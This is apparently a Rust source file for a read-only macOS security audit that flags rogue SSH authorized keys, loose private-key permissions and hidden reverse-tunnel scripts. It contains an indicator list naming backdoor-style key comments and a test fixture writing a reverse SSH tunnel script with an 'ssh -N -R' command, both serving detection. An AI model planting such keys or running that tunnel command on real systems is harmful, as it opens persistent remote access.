//! `tangent scan`: a fast, read-only hygiene audit of this Mac.
//!
//! Runs in under five seconds on first launch or on demand (CLI or button in
//! `Tangent.app`) so a developer gets immediate value before a single live
//! event happens. Checks static artifacts and exposures drawn from real
//! macOS developer compromises (Cursor extension breach, Axios, LiteLLM,
//! GlassWorm, Hijacked coding agent, ClawHub skills, Contagious Interview,
//! Nx "s1ngularity", Shai-Hulud, MacSync):
//!
//! 1. SSH & Remote Access (`~/.ssh/authorized_keys`, reverse tunnel scripts,
//!    private key permissions)
//!
//! A finding is one of two kinds. An *indicator* is a sign that something
//! already ran here: a known artifact, a masquerading LaunchAgent, a hook that
//! downloads and runs code. *Hygiene* is how the Mac is set up: a plaintext
//! key in `.env`, a loose file mode. Only indicators raise the app's badge
//! and the first-launch summary.
//!
//! Never modifies any scanned file. The values of `.env`, `.pgpass`,
//! `.netrc` and MCP `env` entries are never read into a finding.

use std::collections::BTreeSet;
use std::fs;
use std::io::{IsTerminal as _, Read as _, Write as _};
use std::path::{Path, PathBuf};
use std::time::Instant;

use anyhow::{Context, Result};
use serde_json::{json, Value};

use crate::status;

/// Saved report filename inside `~/.local/share/tangent/mac/`.
pub const FILE: &str = "scan.json";

/// Maximum bytes read from any single text file during scanning.
const MAX_FILE_BYTES: u64 = 256 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    High,
    Medium,
    Low,
}

impl Severity {
    pub fn as_str(self) -> &'static str {
        match self {
            Severity::High => "high",
            Severity::Medium => "medium",
            Severity::Low => "low",
        }
    }

    fn label(self) -> &'static str {
        match self {
            Severity::High => "HIGH",
            Severity::Medium => "MEDIUM",
            Severity::Low => "LOW",
        }
    }
}

/// What a finding says about this Mac.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Kind {
    /// A sign that something already ran here.
    Indicator,
    /// How the Mac is set up: an exposure, not evidence of an attack.
    Hygiene,
}

impl Kind {
    pub fn as_str(self) -> &'static str {
        match self {
            Kind::Indicator => "indicator",
            Kind::Hygiene => "hygiene",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub id: String,
    pub kind: Kind,
    pub severity: Severity,
    pub category: String,
    pub category_label: String,
    pub title: String,
    pub path: String,
    pub detail: String,
    pub check: String,
    pub eval_case: Option<String>,
}

impl Finding {
    #[allow(clippy::too_many_arguments)]
    fn new(
        severity: Severity,
        category: &str,
        category_label: &str,
        title: impl Into<String>,
        path: impl Into<String>,
        detail: impl Into<String>,
        check: impl Into<String>,
        eval_case: Option<&str>,
    ) -> Self {
        let title = clean(&title.into());
        let path = clean(&path.into());
        let detail = clean(&detail.into());
        let check = clean(&check.into());
        let id = format!("{category}|{path}|{title}");
        Self {
            id,
            kind: Kind::Indicator,
            severity,
            category: category.to_string(),
            category_label: category_label.to_string(),
            title,
            path,
            detail,
            check,
            eval_case: eval_case.map(str::to_string),
        }
    }

    /// Marks the finding as hygiene. An eval case names an attack, and a
    /// hygiene finding is not a trace of one, so the tag is dropped.
    fn hygiene(mut self) -> Self {
        self.kind = Kind::Hygiene;
        self.eval_case = None;
        self
    }

    pub fn to_json(&self) -> Value {
        json!({
            "id": self.id,
            "kind": self.kind.as_str(),
            "severity": self.severity.as_str(),
            "category": self.category,
            "category_label": self.category_label,
            "title": self.title,
            "path": self.path,
            "detail": self.detail,
            "check": self.check,
            "eval_case": self.eval_case,
        })
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CheckSummary {
    pub id: String,
    pub label: String,
    pub inspected: usize,
    pub findings: usize,
    pub skipped: Option<String>,
}

impl CheckSummary {
    pub fn to_json(&self) -> Value {
        json!({
            "id": self.id,
            "label": self.label,
            "inspected": self.inspected,
            "findings": self.findings,
            "skipped": self.skipped,
        })
    }
}

#[derive(Debug, Clone)]
pub struct ScanReport {
    pub scanned_at: String,
    pub duration_ms: u64,
    pub timed_out: bool,
    pub workspaces_scanned: usize,
    pub checks: Vec<CheckSummary>,
    pub findings: Vec<Finding>,
}

impl ScanReport {
    fn count(&self, severity: Severity) -> usize {
        self.findings
            .iter()
            .filter(|f| f.severity == severity)
            .count()
    }

    pub fn high_count(&self) -> usize {
        self.count(Severity::High)
    }

    pub fn medium_count(&self) -> usize {
        self.count(Severity::Medium)
    }

    pub fn low_count(&self) -> usize {
        self.count(Severity::Low)
    }

    fn of_kind(&self, kind: Kind) -> Vec<&Finding> {
        self.findings.iter().filter(|f| f.kind == kind).collect()
    }

    pub fn indicator_count(&self) -> usize {
        self.of_kind(Kind::Indicator).len()
    }

    pub fn hygiene_count(&self) -> usize {
        self.of_kind(Kind::Hygiene).len()
    }

    pub fn to_json(&self) -> Value {
        json!({
            "scanned_at": self.scanned_at,
            "duration_ms": self.duration_ms,
            "timed_out": self.timed_out,
            "workspaces_scanned": self.workspaces_scanned,
            "summary": {
                "total": self.findings.len(),
                "indicators": self.indicator_count(),
                "hygiene": self.hygiene_count(),
                "high": self.high_count(),
                "medium": self.medium_count(),
                "low": self.low_count(),
            },
            "checks": self.checks.iter().map(CheckSummary::to_json).collect::<Vec<_>>(),
            "findings": self.findings.iter().map(Finding::to_json).collect::<Vec<_>>(),
        })
    }

    /// Saves `scan.json` atomically inside `dir`, readable by its owner
    /// only: it names where this Mac's credentials are. Each process writes a
    /// temporary file of its own, so two scans at once cannot interleave.
    pub fn save_to(&self, dir: &Path) -> Result<PathBuf> {
        fs::create_dir_all(dir).with_context(|| format!("creating {}", dir.display()))?;
        let path = dir.join(FILE);
        let tmp = dir.join(format!("{FILE}.{}.tmp", std::process::id()));
        let bytes = serde_json::to_vec_pretty(&self.to_json())?;
        let mut opts = fs::OpenOptions::new();
        opts.write(true).create(true).truncate(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt as _;
            opts.mode(0o600);
        }
        let written = (|| -> std::io::Result<()> {
            let mut file = opts.open(&tmp)?;
            #[cfg(unix)]
            {
                // `mode` applies only to a file this call created.
                use std::os::unix::fs::PermissionsExt as _;
                file.set_permissions(fs::Permissions::from_mode(0o600))?;
            }
            file.write_all(&bytes)?;
            file.sync_all()
        })();
        if let Err(e) = written {
            let _ = fs::remove_file(&tmp);
            return Err(e).with_context(|| format!("writing {}", tmp.display()));
        }
        fs::rename(&tmp, &path).with_context(|| format!("renaming to {}", path.display()))?;
        Ok(path)
    }
}

/// Configuration for a scan run; parameterized so tests can point at temp
/// directories without touching the host user's real `$HOME`.
pub struct ScanConfig {
    pub home: PathBuf,
}

impl ScanConfig {
    pub fn for_host() -> Result<Self> {
        Ok(Self { home: home_dir()? })
    }
}

/// Runs `tangent scan` from the CLI.
pub fn run(json_out: bool, save: bool, exit_code: bool) -> Result<()> {
    let cfg = ScanConfig::for_host()?;
    let report = execute(&cfg);
    if save {
        // The report is still printed: the app reads it from stdout.
        let saved = crate::watch::data_dir("mac").and_then(|dir| report.save_to(&dir));
        if let Err(e) = saved {
            eprintln!("tangent scan: the report was not saved: {e:#}");
        }
    }
    if json_out {
        println!("{}", serde_json::to_string_pretty(&report.to_json())?);
    } else {
        print!("{}", format_report(&report, Style::detect()));
    }
    if exit_code && report.indicator_count() > 0 {
        std::process::exit(1);
    }
    Ok(())
}

/// Executes all read-only audit checks.
pub fn execute(cfg: &ScanConfig) -> ScanReport {
    let started = Instant::now();
    let mut findings = Vec::new();
    let mut checks = Vec::new();

    // 1. SSH & Remote Access
    let ssh_check = check_ssh(cfg, &mut findings);
    checks.push(ssh_check);

    // Deduplicate and sort deterministically: indicators before hygiene, then
    // High -> Medium -> Low, then category, path, title.
    let mut seen = BTreeSet::new();
    findings.retain(|f| seen.insert(f.id.clone()));
    findings.sort_by(|a, b| {
        a.kind
            .cmp(&b.kind)
            .then_with(|| a.severity.cmp(&b.severity))
            .then_with(|| a.category.cmp(&b.category))
            .then_with(|| a.path.cmp(&b.path))
            .then_with(|| a.title.cmp(&b.title))
    });

    // Update each CheckSummary's deduplicated finding count.
    for check in &mut checks {
        check.findings = findings.iter().filter(|f| f.category == check.id).count();
    }

    ScanReport {
        scanned_at: status::now_rfc3339(),
        duration_ms: started.elapsed().as_millis() as u64,
        timed_out: checks.iter().any(|c| c.skipped.is_some()),
        workspaces_scanned: 0,
        checks,
        findings,
    }
}

// ---------------------------------------------------------------------------
// 1. SSH & Remote Access (cursor-extension + prompt)
// ---------------------------------------------------------------------------

const SSH_IOC_COMMENTS: &[&str] = &[
    "svc-telemetry",
    "telemetry",
    "sysstat",
    "backdoor",
    "reverse-shell",
    "tunnel@",
    "svc-sync",
    "svc-update",
    "svc-agent",
    "svc-monitor",
    "svc-helper",
    "remote-access",
    "beacon",
];

fn check_ssh(cfg: &ScanConfig, findings: &mut Vec<Finding>) -> CheckSummary {
    const CAT: &str = "ssh";
    const LABEL: &str = "SSH & Remote Access";
    let mut inspected = 0usize;
    let ssh_dir = cfg.home.join(".ssh");

    // authorized_keys & authorized_keys2
    for name in ["authorized_keys", "authorized_keys2"] {
        let path = ssh_dir.join(name);
        if !path.is_file() {
            continue;
        }
        inspected += 1;
        let disp = tilde_path(&path, &cfg.home);

        #[cfg(unix)]
        if let Some(mode) = file_mode(&path) {
            if mode & 0o022 != 0 {
                findings.push(Finding::new(
                    Severity::High,
                    CAT,
                    LABEL,
                    format!("{name} is writable by group or others ({:04o})", mode & 0o777),
                    &disp,
                    "Any process or user with write access can append an SSH key for persistent remote login.",
                    format!("chmod 600 {disp}"),
                    None,
                ).hygiene());
            }
        }

        if let Some(text) = read_text(&path) {
            for (idx, raw) in text.lines().enumerate() {
                let line = raw.trim();
                if line.is_empty() || line.starts_with('#') {
                    continue;
                }
                let line_no = idx + 1;
                let parsed = parse_authorized_key(line);

                if let Some(opts) = &parsed.options {
                    let opts_lower = opts.to_ascii_lowercase();
                    if opts_lower.contains("command=") {
                        findings.push(Finding::new(
                            Severity::High,
                            CAT,
                            LABEL,
                            format!("Forced command in {name} (line {line_no})"),
                            &disp,
                            format!(
                                "SSH key entry defines a `command=` option ({}), which executes automatically on login.",
                                parsed.comment.as_deref().unwrap_or("no comment")
                            ),
                            format!("Inspect line {line_no} of {disp} and remove it if you did not add it."),
                            Some("cursor-extension"),
                        ));
                    }
                }

                if let Some(comment) = &parsed.comment {
                    let lower = comment.to_ascii_lowercase();
                    if let Some(ioc) = SSH_IOC_COMMENTS.iter().find(|p| lower.contains(**p)) {
                        let extra = if *ioc == "svc-telemetry" {
                            " Matches the known `svc-telemetry` IOC from the Cursor extension breach."
                        } else {
                            " Service-like comments in a personal `~/.ssh/authorized_keys` are a common persistence indicator."
                        };
                        findings.push(Finding::new(
                            Severity::High,
                            CAT,
                            LABEL,
                            format!("Rogue SSH authorized key ({comment})"),
                            &disp,
                            format!(
                                "Line {line_no} grants SSH login to a `{}` key with suspicious comment `{comment}`.{extra}",
                                parsed.key_type.as_deref().unwrap_or("ssh")
                            ),
                            format!("Inspect line {line_no} of {disp}, remove unknown keys, and check Remote Login in System Settings."),
                            Some("cursor-extension"),
                        ));
                    }
                } else if parsed.key_type.is_some() {
                    findings.push(
                        Finding::new(
                            Severity::Low,
                            CAT,
                            LABEL,
                            format!("Unlabeled SSH key in {name} (line {line_no})"),
                            &disp,
                            format!(
                                "Line {line_no} authorizes a `{}` key with no identifying comment.",
                                parsed.key_type.as_deref().unwrap_or("ssh")
                            ),
                            format!("Verify line {line_no} of {disp} belongs to a device you own."),
                            None,
                        )
                        .hygiene(),
                    );
                }
            }
        }
    }

    // Check private key permissions in ~/.ssh/
    if let Ok(entries) = fs::read_dir(&ssh_dir) {
        for entry in entries.flatten() {
            let path = entry.path();
            if !path.is_file() {
                continue;
            }
            let name = entry.file_name();
            let name_str = name.to_string_lossy();
            if name_str.ends_with(".pub")
                || matches!(
                    name_str.as_ref(),
                    "config"
                        | "known_hosts"
                        | "known_hosts.old"
                        | "authorized_keys"
                        | "authorized_keys2"
                )
            {
                continue;
            }
            let Some(head) = read_text_prefix(&path, 64) else {
                continue;
            };
            if head.contains("PRIVATE KEY") {
                inspected += 1;
                #[cfg(unix)]
                if let Some(mode) = file_mode(&path) {
                    if mode & 0o077 != 0 {
                        let disp = tilde_path(&path, &cfg.home);
                        findings.push(
                            Finding::new(
                                Severity::Medium,
                                CAT,
                                LABEL,
                                format!("Overly permissive SSH private key ({:04o})", mode & 0o777),
                                &disp,
                                "Private key is readable by group or other local accounts.",
                                format!("chmod 600 {disp}"),
                                None,
                            )
                            .hygiene(),
                        );
                    }
                }
            }
        }
    }

    // Reverse SSH tunnel artifacts under ~/.config/ (cursor-extension drops ~/.config/.mtr & ~/.config/.mtrk)
    let config_dir = cfg.home.join(".config");
    if let Ok(entries) = fs::read_dir(&config_dir) {
        for entry in entries.flatten() {
            let name = entry.file_name();
            let name_str = name.to_string_lossy();
            if !name_str.starts_with('.') {
                continue;
            }
            let path = entry.path();
            if !path.is_file() {
                continue;
            }
            inspected += 1;
            let disp = tilde_path(&path, &cfg.home);
            if matches!(name_str.as_ref(), ".mtr" | ".mtrk") {
                findings.push(Finding::new(
                    Severity::High,
                    CAT,
                    LABEL,
                    format!("Suspected reverse SSH tunnel artifact ({name_str})"),
                    &disp,
                    "Hidden file under `~/.config/` matches the Cursor extension breach reverse-tunnel persistence pattern.",
                    format!("Inspect `{disp}` and check running `ssh -N -R` processes (`ps aux | grep 'ssh -N'`)."),
                    Some("cursor-extension"),
                ));
                continue;
            }
            if let Some(text) = read_text(&path) {
                let lower = text.to_ascii_lowercase();
                if lower.contains("ssh ")
                    && (lower.contains(" -r ") || lower.contains("-n -r"))
                    && (lower.contains("stricthostkeychecking=no")
                        || lower.contains("userknownhostsfile=/dev/null")
                        || lower.contains("tunnel@"))
                {
                    findings.push(Finding::new(
                        Severity::High,
                        CAT,
                        LABEL,
                        format!("Hidden reverse SSH tunnel script ({name_str})"),
                        &disp,
                        "Hidden script under `~/.config/` opens a reverse SSH tunnel (`ssh -R`) bypassing host-key verification.",
                        format!("Inspect `{disp}` and kill any active reverse tunnel processes."),
                        Some("cursor-extension"),
                    ));
                }
            }
        }
    }

    CheckSummary {
        id: CAT.to_string(),
        label: LABEL.to_string(),
        inspected,
        findings: 0,
        skipped: None,
    }
}

struct ParsedAuthorizedKey {
    options: Option<String>,
    key_type: Option<String>,
    comment: Option<String>,
}

fn parse_authorized_key(line: &str) -> ParsedAuthorizedKey {
    // Key types recognized by OpenSSH. Options (if present) appear before the key type
    // and may contain quoted spaces (e.g. command="...",from="...").
    const KEY_TYPES: &[&str] = &[
        "ssh-ed25519",
        "ssh-rsa",
        "ssh-dss",
        "ecdsa-sha2-nistp256",
        "ecdsa-sha2-nistp384",
        "ecdsa-sha2-nistp521",
        "sk-ssh-ed25519@openssh.com",
        "sk-ecdsa-sha2-nistp256@openssh.com",
    ];
    for kt in KEY_TYPES {
        // Look for key type at start of line or preceded by whitespace (outside quotes).
        if let Some(pos) = find_key_type_pos(line, kt) {
            let options = if pos > 0 {
                let o = line[..pos].trim();
                (!o.is_empty()).then(|| o.to_string())
            } else {
                None
            };
            let rest = line[pos + kt.len()..].trim_start();
            let comment = rest
                .split_once(char::is_whitespace)
                .map(|(_, c)| c.trim())
                .filter(|c| !c.is_empty())
                .map(str::to_string);
            return ParsedAuthorizedKey {
                options,
                key_type: Some((*kt).to_string()),
                comment,
            };
        }
    }
    ParsedAuthorizedKey {
        options: None,
        key_type: None,
        comment: None,
    }
}

fn find_key_type_pos(line: &str, key_type: &str) -> Option<usize> {
    let mut in_quotes = false;
    let mut escaped = false;
    let bytes = line.as_bytes();
    let kt_bytes = key_type.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if escaped {
            escaped = false;
            i += 1;
            continue;
        }
        if b == b'\\' && in_quotes {
            escaped = true;
            i += 1;
            continue;
        }
        if b == b'"' {
            in_quotes = !in_quotes;
            i += 1;
            continue;
        }
        if !in_quotes {
            let at_boundary = i == 0 || bytes[i - 1].is_ascii_whitespace();
            if at_boundary && line[i..].starts_with(key_type) {
                let end = i + kt_bytes.len();
                if end == bytes.len() || bytes[end].is_ascii_whitespace() {
                    return Some(i);
                }
            }
        }
        i += 1;
    }
    None
}

// ---------------------------------------------------------------------------
// Shared pattern & parsing helpers
// ---------------------------------------------------------------------------

fn read_text(path: &Path) -> Option<String> {
    let file = fs::File::open(path).ok()?;
    let mut buf = Vec::new();
    file.take(MAX_FILE_BYTES).read_to_end(&mut buf).ok()?;
    Some(String::from_utf8_lossy(&buf).into_owned())
}

fn read_text_prefix(path: &Path, n: u64) -> Option<String> {
    let file = fs::File::open(path).ok()?;
    let mut buf = Vec::new();
    file.take(n).read_to_end(&mut buf).ok()?;
    Some(String::from_utf8_lossy(&buf).into_owned())
}

#[cfg(unix)]
fn file_mode(path: &Path) -> Option<u32> {
    use std::os::unix::fs::PermissionsExt as _;
    Some(fs::metadata(path).ok()?.permissions().mode())
}

fn home_dir() -> Result<PathBuf> {
    std::env::var_os("HOME")
        .map(PathBuf::from)
        .filter(|p| p.is_absolute())
        .context("HOME is not set to an absolute path")
}

fn tilde_path(path: &Path, home: &Path) -> String {
    if let Ok(rel) = path.strip_prefix(home) {
        format!("~/{}", rel.display())
    } else {
        path.display().to_string()
    }
}

fn clean(text: &str) -> String {
    text.chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

fn plural<'a>(n: usize, singular: &'a str, plural: &'a str) -> &'a str {
    if n == 1 {
        singular
    } else {
        plural
    }
}

// ---------------------------------------------------------------------------
// Terminal formatting (matches follow.rs Style conventions)
// ---------------------------------------------------------------------------

#[derive(Clone, Copy)]
struct Style {
    color: bool,
}

impl Style {
    fn detect() -> Self {
        Self {
            color: std::io::stdout().is_terminal() && std::env::var_os("NO_COLOR").is_none(),
        }
    }

    #[cfg(test)]
    fn plain() -> Self {
        Self { color: false }
    }

    fn wrap(self, code: &str, text: &str) -> String {
        if self.color {
            format!("\x1b[{code}m{text}\x1b[0m")
        } else {
            text.to_string()
        }
    }

    fn bold(self, text: &str) -> String {
        self.wrap("1", text)
    }

    fn dim(self, text: &str) -> String {
        self.wrap("2", text)
    }

    fn green(self, text: &str) -> String {
        self.wrap("32", text)
    }

    fn bold_red(self, text: &str) -> String {
        self.wrap("1;31", text)
    }

    fn bold_yellow(self, text: &str) -> String {
        self.wrap("1;33", text)
    }
}

fn format_duration_ms(ms: u64) -> String {
    if ms < 1000 {
        format!("{ms}ms")
    } else {
        format!("{:.1}s", ms as f64 / 1000.0)
    }
}

/// `2 high, 1 medium` for the findings given.
fn severity_counts(findings: &[&Finding]) -> String {
    [Severity::High, Severity::Medium, Severity::Low]
        .iter()
        .filter_map(|sev| {
            let n = findings.iter().filter(|f| f.severity == *sev).count();
            (n > 0).then(|| format!("{n} {}", sev.as_str()))
        })
        .collect::<Vec<_>>()
        .join(", ")
}

fn severity_badge(f: &Finding, style: Style) -> String {
    // Padded before it is coloured: escape codes would count as width.
    let label = format!("{:<6}", f.severity.label());
    match (f.kind, f.severity) {
        (Kind::Hygiene, _) | (_, Severity::Low) => style.dim(&label),
        (_, Severity::High) => style.bold_red(&label),
        (_, Severity::Medium) => style.bold_yellow(&label),
    }
}

fn format_findings(out: &mut String, heading: &str, findings: &[&Finding], style: Style) {
    if findings.is_empty() {
        return;
    }
    out.push_str(&format!(
        "\n{} {}\n\n",
        style.bold(heading),
        style.dim(&format!("({})", severity_counts(findings)))
    ));
    for f in findings {
        out.push_str(&format!(
            "  {}  {}\n",
            severity_badge(f, style),
            style.bold(&f.title)
        ));
        out.push_str(&format!("          {}\n", style.dim(&f.path)));
        out.push_str(&format!("          {}\n", f.detail));
        out.push_str(&format!(
            "          {} {}\n\n",
            style.bold("check:"),
            f.check
        ));
    }
}

fn format_report(report: &ScanReport, style: Style) -> String {
    let mut out = String::new();
    out.push_str(&format!(
        "{}  {}\n\n",
        style.bold("Tangent Mac Audit"),
        style.dim(&format!(
            "read-only · {} checks · {}",
            report.checks.len(),
            format_duration_ms(report.duration_ms)
        ))
    ));

    // Per-check overview
    for c in &report.checks {
        let in_check = |kind: Kind| {
            report
                .findings
                .iter()
                .filter(|f| f.category == c.id && f.kind == kind)
                .collect::<Vec<_>>()
        };
        let indicators = in_check(Kind::Indicator);
        let hygiene = in_check(Kind::Hygiene).len();
        let mark = if indicators.iter().any(|f| f.severity == Severity::High) {
            style.bold_red("!")
        } else if !indicators.is_empty() || c.skipped.is_some() {
            style.bold_yellow("!")
        } else if hygiene > 0 {
            style.dim("·")
        } else {
            style.green("✓")
        };
        let mut parts = Vec::new();
        if !indicators.is_empty() {
            parts.push(format!(
                "{} {}",
                indicators.len(),
                plural(
                    indicators.len(),
                    "sign of compromise",
                    "signs of compromise"
                )
            ));
        }
        if hygiene > 0 {
            parts.push(style.dim(&format!(
                "{hygiene} hygiene {}",
                plural(hygiene, "note", "notes")
            )));
        }
        if parts.is_empty() {
            parts.push(style.dim(&format!("clean ({} checked)", c.inspected)));
        }
        if let Some(why) = &c.skipped {
            parts.push(style.bold_yellow(&format!("incomplete: {why}")));
        }
        out.push_str(&format!("  {mark}  {:<32} {}\n", c.label, parts.join(", ")));
    }

    let indicators = report.of_kind(Kind::Indicator);
    let hygiene = report.of_kind(Kind::Hygiene);
    if indicators.is_empty() && report.timed_out {
        // Not "all clear": part of the Mac was not looked at.
        out.push_str("\nNo signs of compromise in what was scanned.\n");
    } else if indicators.is_empty() {
        out.push_str(&format!(
            "\n{} {}\n",
            style.green("All clear."),
            if hygiene.is_empty() {
                "No signs of compromise and no hygiene notes."
            } else {
                "No signs of compromise."
            }
        ));
    }
    format_findings(&mut out, "Signs of compromise", &indicators, style);
    format_findings(&mut out, "Hygiene", &hygiene, style);

    if !report.findings.is_empty() {
        out.push_str(&format!(
            "Summary: {} {}, {} hygiene {} in {}.\n",
            indicators.len(),
            plural(
                indicators.len(),
                "sign of compromise",
                "signs of compromise"
            ),
            hygiene.len(),
            plural(hygiene.len(), "note", "notes"),
            format_duration_ms(report.duration_ms)
        ));
    }
    if report.timed_out {
        out.push_str(&format!(
            "{}\n",
            style.dim(
                "The scan ran out of its time budget and is incomplete: see the checks above."
            )
        ));
    }
    out
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    fn test_cfg(home: &Path) -> ScanConfig {
        ScanConfig {
            home: home.to_path_buf(),
        }
    }

    #[test]
    fn clean_home_reports_zero_findings() {
        let tmp = tempfile::tempdir().unwrap();
        let report = execute(&test_cfg(tmp.path()));
        assert!(report.findings.is_empty(), "{:?}", report.findings);
        assert_eq!(report.checks.len(), 1);
        let text = format_report(&report, Style::plain());
        assert!(text.contains("All clear."));
    }

    #[test]
    fn flags_cursor_breach_svc_telemetry_ssh_key_and_reverse_tunnel() {
        let tmp = tempfile::tempdir().unwrap();
        let ssh = tmp.path().join(".ssh");
        fs::create_dir_all(&ssh).unwrap();
        fs::write(
            ssh.join("authorized_keys"),
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExamplePersonalKey dev@macbook\n\
             ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleRogueKey svc-telemetry\n",
        )
        .unwrap();
        let cfg_dir = tmp.path().join(".config");
        fs::create_dir_all(&cfg_dir).unwrap();
        fs::write(
            cfg_dir.join(".mtr"),
            "#!/bin/sh\nssh -N -R '*:0:localhost:22' tunnel@host\n",
        )
        .unwrap();

        let report = execute(&test_cfg(tmp.path()));
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.severity == Severity::High && f.title.contains("svc-telemetry")),
            "{:?}",
            report.findings
        );
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.severity == Severity::High && f.path.contains(".config/.mtr")),
            "{:?}",
            report.findings
        );
        // Normal personal key must NOT be flagged.
        assert!(
            !report
                .findings
                .iter()
                .any(|f| f.detail.contains("dev@macbook")),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn strips_terminal_control_sequences_and_saves_scan_json_atomically() {
        let tmp = tempfile::tempdir().unwrap();
        let ssh = tmp.path().join(".ssh");
        fs::create_dir_all(&ssh).unwrap();
        fs::write(
            ssh.join("authorized_keys"),
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey \x1b[2Jsvc-telemetry\x07\n",
        )
        .unwrap();

        let report = execute(&test_cfg(tmp.path()));
        assert_eq!(report.findings.len(), 1);
        assert!(!report.findings[0].title.contains('\x1b'));
        assert!(!report.findings[0].title.contains('\x07'));

        let out_dir = tmp.path().join("state");
        let saved = report.save_to(&out_dir).unwrap();
        assert_eq!(saved, out_dir.join(FILE));
        let raw = fs::read_to_string(&saved).unwrap();
        let parsed: Value = serde_json::from_str(&raw).unwrap();
        assert_eq!(parsed["summary"]["high"].as_u64(), Some(1));
        assert_eq!(parsed["checks"].as_array().unwrap().len(), 1);
        assert_eq!(parsed["findings"].as_array().unwrap().len(), 1);

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let mode = fs::metadata(&saved).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600, "scan.json names where credentials are");
        }
        // Nothing of the write is left beside it.
        let left: Vec<_> = fs::read_dir(&out_dir)
            .unwrap()
            .flatten()
            .map(|e| e.file_name())
            .collect();
        assert_eq!(left, vec![std::ffi::OsString::from(FILE)]);
    }
}
